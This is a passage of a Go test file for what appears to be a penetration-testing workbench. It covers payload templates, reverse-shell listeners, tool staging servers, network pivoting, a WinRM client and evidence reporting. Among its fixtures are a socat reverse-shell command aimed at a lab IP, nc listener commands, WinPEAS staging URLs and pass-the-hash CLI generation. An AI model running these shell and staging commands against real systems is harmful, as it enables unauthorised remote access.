		t.Errorf("unexpected template ID: %s", loaded[0].ID)
	}

	// 4. Render payload with LHOST and LPORT
	renderRes, err := app.RenderPayload(core.PayloadRenderOptions{
		TemplateID: "tmpl-socat-reverse",
		LHOST:      "10.10.14.33",
		LPORT:      8443,
		Encoding:   "none",
	})
	if err != nil {
		t.Fatalf("RenderPayload failed: %v", err)
	}
	expectedCmd := "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:10.10.14.33:8443"
	if renderRes.Rendered != expectedCmd {
		t.Errorf("expected rendered payload:\n%s\ngot:\n%s", expectedCmd, renderRes.Rendered)
	}

	// 5. Save rendered payload as Snippet into Vault
	snip, err := app.SavePayloadAsSnippet(core.PayloadRenderOptions{
		TemplateID: "tmpl-socat-reverse",
		LHOST:      "10.10.14.33",
		LPORT:      8443,
		Encoding:   "none",
	}, "Socat Quick Shell")
	if err != nil {
		t.Fatalf("SavePayloadAsSnippet failed: %v", err)
	}
	if snip.Name != "Socat Quick Shell" {
		t.Errorf("unexpected snippet name: %s", snip.Name)
	}

	// Verify snippet exists in vault
	summary, err := app.GetVaultSummary()
	if err != nil {
		t.Fatalf("GetVaultSummary failed: %v", err)
	}
	foundSnip := false
	for _, s := range summary.Snippets {
		if s.ID == snip.ID {
			foundSnip = true
			if s.Body != expectedCmd {
				t.Errorf("snippet body mismatch: %s", s.Body)
			}
			break
		}
	}
	if !foundSnip {
		t.Errorf("saved snippet not found in vault summary")
	}

	// 6. Delete template from external file
	if err := app.DeletePayloadTemplate("tmpl-socat-reverse"); err != nil {
		t.Fatalf("DeletePayloadTemplate failed: %v", err)
	}
	postDelete, err := app.ListPayloadTemplates()
	if err != nil {
		t.Fatalf("ListPayloadTemplates post-delete failed: %v", err)
	}
	if len(postDelete) != 0 {
		t.Errorf("expected 0 templates after delete, got %d", len(postDelete))
	}

	// 7. Directory-only path should automatically append default filename "payload_templates.json"
	tmpFolder := t.TempDir()
	dirCfg, err := app.SetPayloadTemplatesPath(tmpFolder)
	if err != nil {
		t.Fatalf("SetPayloadTemplatesPath with folder failed: %v", err)
	}
	expectedFolderFile := filepath.Join(tmpFolder, "payload_templates.json")
	if dirCfg.FilePath != expectedFolderFile {
		t.Errorf("expected %q, got %q", expectedFolderFile, dirCfg.FilePath)
	}

	// 8. Snippet chains external file & directory resolution
	chainsDir := t.TempDir()
	chainsCfg, err := app.SetSnippetChainsPath(chainsDir)
	if err != nil {
		t.Fatalf("SetSnippetChainsPath with folder failed: %v", err)
	}
	expectedChainsFile := filepath.Join(chainsDir, "snippet_chains.json")
	if chainsCfg.FilePath != expectedChainsFile {
		t.Errorf("expected %q, got %q", expectedChainsFile, chainsCfg.FilePath)
	}
	loadedChains, err := app.ListSnippetChainsFromFile()
	if err != nil {
		t.Fatalf("ListSnippetChainsFromFile failed: %v", err)
	}
	if len(loadedChains) == 0 {
		t.Errorf("expected initialized built-in chains in external file, got 0")
	}
}

func TestApp_ListenerManager_F32(t *testing.T) {
	tmpVault := filepath.Join(t.TempDir(), "test_listeners_vault.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmpVault})
	if err := store.Initialize(context.Background(), ""); err != nil {
		t.Fatalf("store.Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	// 1. Initial list returns default profiles when vault has none
	profiles, err := app.ListListenerProfiles()
	if err != nil {
		t.Fatalf("ListListenerProfiles failed: %v", err)
	}
	if len(profiles) == 0 {
		t.Fatalf("expected at least 1 default profile, got 0")
	}

	// 2. Save a custom profile
	customProf := core.ListenerProfile{
		ID:           "prof-custom-443",
		Name:         "Custom HTTPS Reverse Listener",
		Kind:         "reverse",
		Tool:         "nc",
		BindAddress:  "0.0.0.0",
		BindPort:     443,
		AutoSpawnTab: true,
	}
	if err := app.SaveListenerProfile(customProf); err != nil {
		t.Fatalf("SaveListenerProfile failed: %v", err)
	}

	// 2b. Saving the first custom profile must NOT drop the built-in templates:
	// they are persisted on first save so they coexist with user profiles (F-32).
	afterSave, err := app.ListListenerProfiles()
	if err != nil {
		t.Fatalf("ListListenerProfiles after save failed: %v", err)
	}
	wantCount := len(core.DefaultBuiltinListenerProfiles()) + 1
	if len(afterSave) != wantCount {
		t.Fatalf("expected %d profiles (defaults + custom) after first save, got %d", wantCount, len(afterSave))
	}
	foundCustom, foundBuiltin := false, false
	for _, p := range afterSave {
		if p.ID == "prof-custom-443" {
			foundCustom = true
		}
		if p.ID == "prof-builtin-https-443" {
			foundBuiltin = true
		}
	}
	if !foundCustom {
		t.Errorf("custom profile missing after save")
	}
	if !foundBuiltin {
		t.Errorf("built-in template profile was dropped after saving a custom profile")
	}

	// 3. Command generation
	cmd := app.GenerateListenerCommand(customProf)
	if cmd != "nc -lvnp 443" {
		t.Errorf("expected 'nc -lvnp 443', got: %s", cmd)
	}

	// 4. Start a real built-in managed listener on a free loopback/wildcard port and verify real socket bind
	probeLn, pErr := net.Listen("tcp", "127.0.0.1:0")
	if pErr != nil {
		t.Fatalf("allocate ephemeral port failed: %v", pErr)
	}
	freePort := uint16(probeLn.Addr().(*net.TCPAddr).Port)
	_ = probeLn.Close()

	liveProf := core.ListenerProfile{
		ID:           "prof-live-builtin",
		Name:         "Live Native Catcher",
		Kind:         "reverse",
		Tool:         "builtin",
		BindAddress:  "0.0.0.0",
		BindPort:     freePort,
		AutoSpawnTab: true,
	}
	info, err := app.StartManagedListener(liveProf)
	if err != nil {
		t.Fatalf("StartManagedListener failed: %v", err)
	}
	if info == nil || info.Status != "listening" || info.BindAddress != "0.0.0.0" || info.BindPort != freePort {
		t.Fatalf("unexpected listener info: %+v", info)
	}

	// Verify real TCP socket is actually listening on the port
	conn, dialErr := net.DialTimeout("tcp", fmt.Sprintf("127.0.0.1:%d", freePort), time.Second)
	if dialErr != nil {
		t.Fatalf("expected live TCP listener on port %d, dial failed: %v", freePort, dialErr)
	}
	_ = conn.Close()

	// 5. List active listeners
	activeList := app.ListActiveManagedListeners()
	if len(activeList) != 1 {
		t.Fatalf("expected 1 active listener, got %d", len(activeList))
	}
	if activeList[0].ID != info.ID {
		t.Errorf("ID mismatch: %s vs %s", activeList[0].ID, info.ID)
	}

	// 6. Stop managed listener
	if err := app.StopManagedListener(info.ID); err != nil {
		t.Fatalf("StopManagedListener failed: %v", err)
	}
	afterStop := app.ListActiveManagedListeners()
	if len(afterStop) != 0 {
		t.Fatalf("expected 0 active listeners after stop, got %d", len(afterStop))
	}

	// 7. Delete profile
	if err := app.DeleteListenerProfile("prof-custom-443"); err != nil {
		t.Fatalf("DeleteListenerProfile failed: %v", err)
	}
}

// TestApp_ListenerTemplates_Reseed_F32 reproduces a vault left in the pre-fix
// state (custom profiles present, built-in templates lost) and verifies that
// ListListenerProfiles re-seeds the missing templates exactly once (F-32).
func TestApp_ListenerTemplates_Reseed_F32(t *testing.T) {
	vaultFile := filepath.Join(t.TempDir(), "test.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: vaultFile})
	if err := store.Initialize(context.Background(), "master"); err != nil {
		t.Fatalf("Initialize failed: %v", err)
	}

	// Simulate the damaged state: a single custom profile, no built-ins, written
	// straight to the store so the app-level seeding does not run.
	custom := core.ListenerProfile{
		ID: "prof-custom-9001", Name: "My Catcher", Kind: "reverse",
		Tool: "builtin", BindAddress: "0.0.0.0", BindPort: 9001,
	}
	if err := store.SaveListenerProfile(custom); err != nil {
		t.Fatalf("seed custom profile failed: %v", err)
	}

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, func(context.Context, string, ...interface{}) {})
	app.ctx = context.Background()

	profiles, err := app.ListListenerProfiles()
	if err != nil {
		t.Fatalf("ListListenerProfiles failed: %v", err)
	}
	wantCount := len(core.DefaultBuiltinListenerProfiles()) + 1
	if len(profiles) != wantCount {
		t.Fatalf("expected %d profiles after reseed, got %d", wantCount, len(profiles))
	}

	// The reseed must be persisted and must not run again (so later deletions of
	// individual templates stick). Deleting all built-ins but keeping the custom
	// is the only resurrect path, which is acceptable.
	stored, err := store.ListListenerProfiles()
	if err != nil {
		t.Fatalf("store list failed: %v", err)
	}
	if len(stored) != wantCount {
		t.Fatalf("reseed was not persisted: store has %d profiles", len(stored))
	}
	foundCustom := false
	for _, p := range stored {
		if p.ID == "prof-custom-9001" {
			foundCustom = true
		}
	}
	if !foundCustom {
		t.Errorf("custom profile lost during reseed")
	}
}

func TestApp_FileTransferHelper_F31(t *testing.T) {
	vaultFile := filepath.Join(t.TempDir(), "test.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: vaultFile})
	if err := store.Initialize(context.Background(), "master"); err != nil {
		t.Fatalf("Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	stagingDir := t.TempDir()
	toolFile := filepath.Join(stagingDir, "winpeas.exe")
	if err := os.WriteFile(toolFile, []byte("MZ-dummy-payload"), 0o600); err != nil {
		t.Fatal(err)
	}

	// 1. Enumerate files in staging directory
	files, err := app.ListHostedTransferFiles(stagingDir)
	if err != nil {
		t.Fatalf("ListHostedTransferFiles failed: %v", err)
	}
	if len(files) != 1 || files[0].Name != "winpeas.exe" {
		t.Fatalf("unexpected hosted files: %+v", files)
	}

	// 2. Compute SHA-256 and MD5 checksums + ensure traversal blocked
	hashed, err := app.HashHostedTransferFile(stagingDir, "winpeas.exe")
	if err != nil {
		t.Fatalf("HashHostedTransferFile failed: %v", err)
	}
	if len(hashed.SHA256) != 64 || len(hashed.MD5) != 32 {
		t.Fatalf("expected valid SHA-256 and MD5 hashes, got %+v", hashed)
	}
	if _, err := app.HashHostedTransferFile(stagingDir, "../outside.txt"); err == nil {
		t.Fatal("expected traversal attempt in HashHostedTransferFile to fail")
	}

	// 3. Start built-in HTTP staging server
	info, err := app.StartFileTransferServer(core.FileTransferServerConfig{
		Name:         "WinPEAS Server",
		Kind:         core.FileServerKindBuiltin,
		Directory:    stagingDir,
		BindAddress:  "127.0.0.1",
		Port:         19843,
		EnableUpload: true,
	})
	if err != nil {
		t.Fatalf("StartFileTransferServer failed: %v", err)
	}
	if info.Status != "running" || info.Port != 19843 {
		t.Fatalf("unexpected server info: %+v", info)
	}

	active := app.ListFileTransferServers()
	if len(active) != 1 || active[0].ID != info.ID {
		t.Fatalf("expected 1 running file transfer server, got %+v", active)
	}

	// Duplicate port conflict prevented
	if _, err := app.StartFileTransferServer(core.FileTransferServerConfig{
		Kind:        core.FileServerKindBuiltin,
		Directory:   stagingDir,
		BindAddress: "127.0.0.1",
		Port:        19843,
	}); err == nil {
		t.Fatal("expected duplicate port start to fail")
	}

	// 4. Generate target commands with embedded checksums
	cmdSet := app.GenerateFileTransferCommands(core.FileTransferCommandOptions{
		Filename:     "winpeas.exe",
		LocalIP:      "10.10.14.8",
		Port:         19843,
		TargetOS:     "windows",
		SHA256:       hashed.SHA256,
		MD5:          hashed.MD5,
		EnableUpload: true,
	})
	if cmdSet.URL != "http://10.10.14.8:19843/winpeas.exe" || len(cmdSet.Methods) == 0 {
		t.Fatalf("unexpected command set: %+v", cmdSet)
	}

	// 5. External CLI preview generation
	pyCmd := app.GenerateFileServerCommand(core.FileTransferServerConfig{
		Kind:      core.FileServerKindUpdog,
		Directory: stagingDir,
		Port:      8443,
		UseTLS:    true,
	})
	if !strings.Contains(pyCmd, "updog") || !strings.Contains(pyCmd, "--ssl") {
		t.Fatalf("unexpected external server command preview: %s", pyCmd)
	}

	// 6. Stop staging server cleanly
	if err := app.StopFileTransferServer(info.ID); err != nil {
		t.Fatalf("StopFileTransferServer failed: %v", err)
	}
	if len(app.ListFileTransferServers()) != 0 {
		t.Fatal("expected 0 active servers after stop")
	}
}

func TestApp_PivotManager_F24(t *testing.T) {
	vaultFile := filepath.Join(t.TempDir(), "test.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: vaultFile})
	if err := store.Initialize(context.Background(), "master"); err != nil {
		t.Fatalf("Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	// 1. Starter templates & binary scan
	defaults := app.GetDefaultNetworkRoutes()
	if len(defaults) == 0 {
		t.Fatal("expected starter pivot presets")
	}
	bins := app.DetectPivotBinaries()
	if len(bins) != 3 {
		t.Fatalf("expected 3 binary checks (ligolo-ng, chisel, sshuttle), got %d", len(bins))
	}

	// 2. Vault CRUD for NetworkRoute
	route := core.NetworkRoute{
		ID:            "route-app-1",
		EngagementID:  "eng-1",
		Name:          "DC01 Ligolo Relay",
		Tool:          "ligolo-ng",
		BindAddress:   "0.0.0.0",
		ListenPort:    11601,
		InterfaceName: "ligolo_dc",
		Subnets:       []string{"10.10.30.0/24"},
		SelfCert:      true,
		IgnoreCert:    true,
	}
	if err := app.SaveNetworkRoute(route); err != nil {
		t.Fatalf("SaveNetworkRoute failed: %v", err)
	}
	saved, err := app.ListNetworkRoutes()
	if err != nil || len(saved) != 1 || saved[0].ID != "route-app-1" {
		t.Fatalf("expected 1 saved route, got %+v (err=%v)", saved, err)
	}

	// 3. Command generation
	cmdSet := app.BuildPivotCommands(route, "10.10.14.9")
	if !strings.Contains(cmdSet.LinuxAgentCmd, "10.10.14.9:11601") || len(cmdSet.RouteCommands) == 0 {
		t.Fatalf("unexpected BuildPivotCommands result: %+v", cmdSet)
	}

	// 4. Starting with nonexistent custom binary surfaces error state in ListActivePivotInstances
	route.BinaryPath = `Z:\nonexistent\ligolo-proxy-test.exe`
	info, startErr := app.StartPivotInstance(route)
	if startErr == nil || info == nil || info.Status != "error" {
		t.Fatalf("expected error status for missing binary, got info=%+v err=%v", info, startErr)
	}
	if len(app.ListActivePivotInstances()) != 1 {
		t.Fatalf("expected 1 active/error pivot instance, got %d", len(app.ListActivePivotInstances()))
	}
	if err := app.StopPivotInstance(info.ID); err != nil {
		t.Fatalf("StopPivotInstance dismiss failed: %v", err)
	}

	// 5. Delete saved route
	if err := app.DeleteNetworkRoute("route-app-1"); err != nil {
		t.Fatalf("DeleteNetworkRoute failed: %v", err)
	}
	afterDel, err := app.ListNetworkRoutes()
	if err != nil || len(afterDel) != 0 {
		t.Fatalf("expected 0 routes after delete, got %+v", afterDel)
	}
}

func TestApp_TwoStepSshPivot_F24(t *testing.T) {
	vaultFile := filepath.Join(t.TempDir(), "test.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: vaultFile})
	if err := store.Initialize(context.Background(), "master"); err != nil {
		t.Fatalf("Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	id := core.IdentityRecord{ID: "id-jump", Label: "Jump User", Username: "operator", Password: "pw"}
	if err := app.SaveIdentity(id); err != nil {
		t.Fatalf("SaveIdentity failed: %v", err)
	}
	jumpHost := core.HostRecord{
		ID:         "host-jump",
		Label:      "DMZ Jump",
		Address:    "10.10.20.5",
		Port:       22,
		IdentityID: "id-jump",
	}
	if err := app.SaveHost(jumpHost); err != nil {
		t.Fatalf("SaveHost failed: %v", err)
	}

	// Launch 2-Step Native SSH Local Forward to internal target (auto-connects relay host)
	tun, err := app.LaunchTwoStepSshPivot(core.TwoStepSshPivotRequest{
		RelayHostID: "host-jump",
		Mode:        "local",
		BindAddress: "127.0.0.1",
		LocalPort:   13389,
		TargetHost:  "10.10.20.10",
		TargetPort:  3389,
		SaveRule:    true,
	})
	if err != nil {
		t.Fatalf("LaunchTwoStepSshPivot failed: %v", err)
	}
	if tun.Status != "active" || tun.BindPort != 13389 || tun.TargetHost != "10.10.20.10" {
		t.Fatalf("unexpected tunnel status: %+v", tun)
	}
	if len(app.GetActiveTunnels()) != 1 {
		t.Fatalf("expected 1 active tunnel, got %d", len(app.GetActiveTunnels()))
	}

	// Verify sshuttle command generation through App binding
	cmdSet := app.BuildPivotCommands(core.NetworkRoute{
		Name:      "sshuttle DMZ",
		Tool:      "sshuttle",
		SshTarget: "operator@10.10.20.5",
		Subnets:   []string{"10.10.20.0/24"},
	}, "")
	if !strings.Contains(cmdSet.LinuxAgentCmd, "sshuttle -r operator@10.10.20.5 10.10.20.0/24") {
		t.Fatalf("unexpected sshuttle BuildPivotCommands output: %+v", cmdSet)
	}
}

func TestApp_RouteHealthCheck_F38(t *testing.T) {
	vaultFile := filepath.Join(t.TempDir(), "test.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: vaultFile})
	if err := store.Initialize(context.Background(), "master"); err != nil {
		t.Fatalf("Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	// Seed a NetworkRoute and a ForwardRule in the vault
	route := core.NetworkRoute{
		ID:            "route-hc-1",
		EngagementID:  "eng-hc",
		Name:          "Internal AD Ligolo",
		Tool:          "ligolo-ng",
		BindAddress:   "127.0.0.1",
		ListenPort:    11601,
		InterfaceName: "ligolo",
		Subnets:       []string{"10.10.20.0/24"},
	}
	if err := app.SaveNetworkRoute(route); err != nil {
		t.Fatalf("SaveNetworkRoute failed: %v", err)
	}

	if err := app.SaveForwardRule(core.ForwardRule{
		ID:          "fwd-hc-1",
		Label:       "Dynamic SOCKS5",
		Type:        core.ForwardDynamic,
		BindAddress: "127.0.0.1",
		BindPort:    1080,
	}); err != nil {
		t.Fatalf("SaveForwardRule failed: %v", err)
	}

	// 1. Validate ParseRouteProbeTargets
	parsed, err := app.ParseRouteProbeTargets("10.10.20.10:445, 10.10.20.10:3389")
	if err != nil || len(parsed) != 2 {
		t.Fatalf("expected 2 parsed targets, got %v (err=%v)", parsed, err)
	}
	if _, err := app.ParseRouteProbeTargets("10.10.20.10:99999"); err == nil {
		t.Fatal("expected out-of-range port error")
	}

	// 2. Passive inspection succeeds without touching any remote network
	report, err := app.RunRouteHealthCheck(core.RouteCheckRequest{
		CheckMode: "local_only",
	})
	if err != nil {
		t.Fatalf("RunRouteHealthCheck failed: %v", err)
	}
	if report.TotalRoutes != 2 {
		t.Fatalf("expected 2 inspected routes (1 pivot + 1 forward rule), got %d", report.TotalRoutes)
	}
	if len(report.OpsecWarnings) == 0 {
		t.Fatal("expected OPSEC notice in report")
	}

	// Verify LastCheck persisted back to NetworkRoute in vault
	savedRoutes, err := app.ListNetworkRoutes()
	if err != nil || len(savedRoutes) != 1 || savedRoutes[0].LastCheck == "" {
		t.Fatalf("expected LastCheck persisted on NetworkRoute, got %+v (err=%v)", savedRoutes, err)
	}

	// 3. Throttled remote probe without explicit confirmation fails safely
	if _, err := app.RunRouteHealthCheck(core.RouteCheckRequest{
		CheckMode:            "throttled_tcp",
		CustomTargets:        []string{"10.10.20.10:445"},
		ConfirmActiveTraffic: false,
	}); err == nil {
		t.Fatal("expected error when active probe traffic confirmation is missing")
	}
}

type testPipeListener struct {
	mu     sync.Mutex
	closed bool
	ch     chan net.Conn
}

func (l *testPipeListener) Accept() (net.Conn, error) {
	c, ok := <-l.ch
	if !ok {
		return nil, net.ErrClosed
	}
	return c, nil
}

func (l *testPipeListener) Close() error {
	l.mu.Lock()
	defer l.mu.Unlock()
	if !l.closed {
		l.closed = true
		close(l.ch)
	}
	return nil
}

func (l *testPipeListener) Addr() net.Addr {
	return &net.TCPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 5985}
}

func (l *testPipeListener) DialContext(ctx context.Context, _ string, _ string) (net.Conn, error) {
	l.mu.Lock()
	closed := l.closed
	l.mu.Unlock()
	if closed {
		return nil, errors.New("listener closed")
	}
	c, s := net.Pipe()
	select {
	case l.ch <- s:
		return c, nil
	case <-ctx.Done():
		_ = c.Close()
		_ = s.Close()
		return nil, ctx.Err()
	}
}

func TestApp_WinrmClient_F41(t *testing.T) {
	ctx := context.Background()
	tmp := filepath.Join(t.TempDir(), "winrm_app_test.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: tmp})
	if err := store.Initialize(ctx, "TestMasterPass123!"); err != nil {
		t.Fatalf("vault init failed: %v", err)
	}

	var eventsMu sync.Mutex
	var emittedData strings.Builder
	emit := func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "terminal:data" && len(optionalData) > 0 {
			if ev, ok := optionalData[0].(core.TerminalDataEvent); ok {
				eventsMu.Lock()
				emittedData.WriteString(ev.Data)
				eventsMu.Unlock()
			}
		}
	}

	app := NewAppWithDependencies(newFakeSshTransport(), nil, store, emit)
	defer app.shutdown(ctx)

	// 1. Save a WinRM profile & verify summary strips raw password/hash
	if err := app.SaveWinrmProfile(core.WinrmProfile{
		ID:       "wp-app-1",
		Name:     "Lab DC01",
		Host:     "10.10.50.10",
		Port:     5985,
		UseTLS:   false,
		AuthType: core.WinrmAuthBasic,
		Username: "CORP\\Administrator",
		Password: "SuperSecretPassword!",
	}); err != nil {
		t.Fatalf("SaveWinrmProfile failed: %v", err)
	}

	summaries, err := app.ListWinrmProfileSummaries()
	if err != nil || len(summaries) != 1 || !summaries[0].HasPassword || summaries[0].HasNtHash {
		t.Fatalf("unexpected summaries: %+v (err=%v)", summaries, err)
	}

	if cli := app.BuildWinrmCLICommand(core.WinrmProfile{
		Host:     "10.10.50.10",
		Port:     5986,
		UseTLS:   true,
		AuthType: core.WinrmAuthPtH,
		Domain:   "CORP",
		Username: "Administrator",
		NtHash:   "31d6cfe0d16ae931b73c59d7e0c089c0",
	}); !strings.Contains(cli, "<NT_HASH>") || strings.Contains(cli, "31d6cfe0") {
		t.Fatalf("expected masked NT hash in CLI preview, got: %s", cli)
	}

	// 2. Spin up in-memory WS-Man Basic server using net.Pipe (sandbox-safe)
	pl := &testPipeListener{ch: make(chan net.Conn, 8)}
	defer func() { _ = pl.Close() }()

	srv := &http.Server{
		Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			if auth := r.Header.Get("Authorization"); auth != "Basic "+base64.StdEncoding.EncodeToString([]byte(`CORP\Administrator:SuperSecretPassword!`)) {
				http.Error(w, "unauthorized", http.StatusUnauthorized)
				return
			}
			bodyBytes, _ := io.ReadAll(r.Body)
			body := string(bodyBytes)
			w.Header().Set("Content-Type", "application/soap+xml;charset=UTF-8")
			switch {
			case strings.Contains(body, "schemas.xmlsoap.org/ws/2004/09/transfer/Create"):
				_, _ = io.WriteString(w, `<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:w="http://schemas.dmtf.org/wbem/wsman/1/wsman.xsd"><s:Body><x:ResourceCreated xmlns:x="http://schemas.xmlsoap.org/ws/2004/09/transfer"><w:ReferenceParameters><w:SelectorSet><w:Selector Name="ShellId">SH-APP-1</w:Selector></w:SelectorSet></w:ReferenceParameters></x:ResourceCreated></s:Body></s:Envelope>`)
			case strings.Contains(body, "schemas.microsoft.com/wbem/wsman/1/windows/shell/Command"):
				_, _ = io.WriteString(w, `<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:rsp="http://schemas.microsoft.com/wbem/wsman/1/windows/shell"><s:Body><rsp:CommandResponse><rsp:CommandId>CMD-APP-1</rsp:CommandId></rsp:CommandResponse></s:Body></s:Envelope>`)
			case strings.Contains(body, "schemas.microsoft.com/wbem/wsman/1/windows/shell/Receive"):
				out := base64.StdEncoding.EncodeToString([]byte("corp\\administrator\r\n"))
				_, _ = fmt.Fprintf(w, `<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope" xmlns:rsp="http://schemas.microsoft.com/wbem/wsman/1/windows/shell"><s:Body><rsp:ReceiveResponse><rsp:Stream Name="stdout" CommandId="CMD-APP-1">%s</rsp:Stream><rsp:CommandState State="http://schemas.microsoft.com/wbem/wsman/1/windows/shell/CommandState/Done"><rsp:ExitCode>0</rsp:ExitCode></rsp:CommandState></rsp:ReceiveResponse></s:Body></s:Envelope>`, out)
			default:
				_, _ = io.WriteString(w, `<s:Envelope xmlns:s="http://www.w3.org/2003/05/soap-envelope"><s:Body/></s:Envelope>`)
			}
		}),
	}
	go func() { _ = srv.Serve(pl) }()
	defer func() { _ = srv.Close() }()

	// Connect strictly by ProfileID — Vault resolves Password in Go!
	info, err := app.connectWinrmWithConfig(core.WinrmConnectRequest{
		ProfileID: "wp-app-1",
	}, winrm.ClientConfig{DialContext: pl.DialContext})
	if err != nil {
		t.Fatalf("connectWinrmWithConfig failed: %v", err)
	}
	if !app.CheckSessionAlive(info.SessionID) {
		t.Fatal("expected WinRM session to register as live session")
	}

	res, err := app.ExecuteWinrmCommand(info.SessionID, "whoami")
	if err != nil || !strings.Contains(res.Stdout, `corp\administrator`) {
		t.Fatalf("ExecuteWinrmCommand unexpected: %+v (err=%v)", res, err)
	}

	if err := app.WriteTerminal(info.SessionID, "whoami\r"); err != nil {
		t.Fatalf("WriteTerminal into WinRM REPL failed: %v", err)
	}
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		eventsMu.Lock()
		got := emittedData.String()
		eventsMu.Unlock()
		if strings.Contains(got, `corp\administrator`) {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	eventsMu.Lock()
	gotTerminal := emittedData.String()
	eventsMu.Unlock()
	if !strings.Contains(gotTerminal, `corp\administrator`) {
		t.Fatalf("expected WinRM REPL output streamed to xterm, got %q", gotTerminal)
	}

	if err := app.DisconnectSession(info.SessionID); err != nil {
		t.Fatalf("DisconnectSession failed: %v", err)
	}
	if app.CheckSessionAlive(info.SessionID) {
		t.Fatal("expected WinRM session to be removed after DisconnectSession")
	}
}

func TestApp_EvidenceReportingExport_F30(t *testing.T) {
	vaultFile := filepath.Join(t.TempDir(), "test.vault")
	store := vault.NewStore(vault.StoreOptions{FilePath: vaultFile})
	if err := store.Initialize(context.Background(), "master"); err != nil {
		t.Fatalf("Initialize failed: %v", err)
	}

	var app *App
	app = NewAppWithDependencies(newFakeSshTransport(), nil, store, func(_ context.Context, eventName string, optionalData ...interface{}) {
		if eventName == "ssh:hostkey-prompt" && len(optionalData) > 0 {
			if info, ok := optionalData[0].(core.HostKeyInfo); ok {
				go func() {
					_ = app.ResolveHostKeyPrompt(info.HostPattern, info.Port, true)
				}()
			}
		}
	})
	app.ctx = context.Background()

	// Seed engagement, two hosts, findings, evidence (reported + internal), ports, and note
	eng := core.Engagement{
		ID:        "eng-f30",
		Name:      "Operation Red Harbor",
		Scope:     "10.50.0.0/16",
		Timeframe: "2026-11",
	}
	if err := app.SaveEngagement(eng); err != nil {
		t.Fatalf("SaveEngagement failed: %v", err)
	}
	h1 := core.HostRecord{ID: "h-1", Label: "DC01", Address: "10.50.1.10", Port: 22}
	h2 := core.HostRecord{ID: "h-2", Label: "APP01", Address: "10.50.1.25", Port: 22}
	if err := app.SaveHost(h1); err != nil {
		t.Fatalf("SaveHost h1 failed: %v", err)
	}
	if err := app.SaveHost(h2); err != nil {
		t.Fatalf("SaveHost h2 failed: %v", err)
	}

	ts := time.Date(2026, 11, 15, 18, 0, 0, 0, time.UTC)
	if err := app.SaveFinding(core.FindingItem{
		ID:           "find-1",
		EngagementID: eng.ID,
		HostID:       h1.ID,
		Title:        "LDAP Signing Disabled",
		Category:     "Active Directory",
		Severity:     "high",
		Status:       core.FindingStatusConfirmed,
		CVSS:         "7.5",
		Description:  "LDAP relay possible against DC01.",
		EvidenceIDs:  []string{"ev-pub", "ev-priv"},
		CreatedAt:    ts,
		UpdatedAt:    ts,
	}); err != nil {
		t.Fatalf("SaveFinding failed: %v", err)
	}
	if err := app.SaveEvidence(core.EvidenceItem{
		ID:           "ev-pub",
		EngagementID: eng.ID,
		FindingID:    "find-1",
		HostID:       h1.ID,
		Category:     "Active Directory",
		Title:        "nxc ldap signing check",
		Type:         core.EvidenceTypeText,
		Content:      "Signing: False",
		Source:       "netexec",
		CapturedAt:   ts,
		InReport:     true,
	}); err != nil {
		t.Fatalf("SaveEvidence ev-pub failed: %v", err)
	}
	if err := app.SaveEvidence(core.EvidenceItem{
		ID:           "ev-priv",
		EngagementID: eng.ID,
		FindingID:    "find-1",
		HostID:       h1.ID,
		Category:     "Credentials",
		Title:        "Internal Scratch Dump",
		Type:         core.EvidenceTypeText,
		Content:      "do-not-export",
		Source:       "manual",
		CapturedAt:   ts,
		InReport:     false,
	}); err != nil {
		t.Fatalf("SaveEvidence ev-priv failed: %v", err)
	}
	if err := app.SaveEvidence(core.EvidenceItem{
		ID:           "ev-app",
		EngagementID: eng.ID,
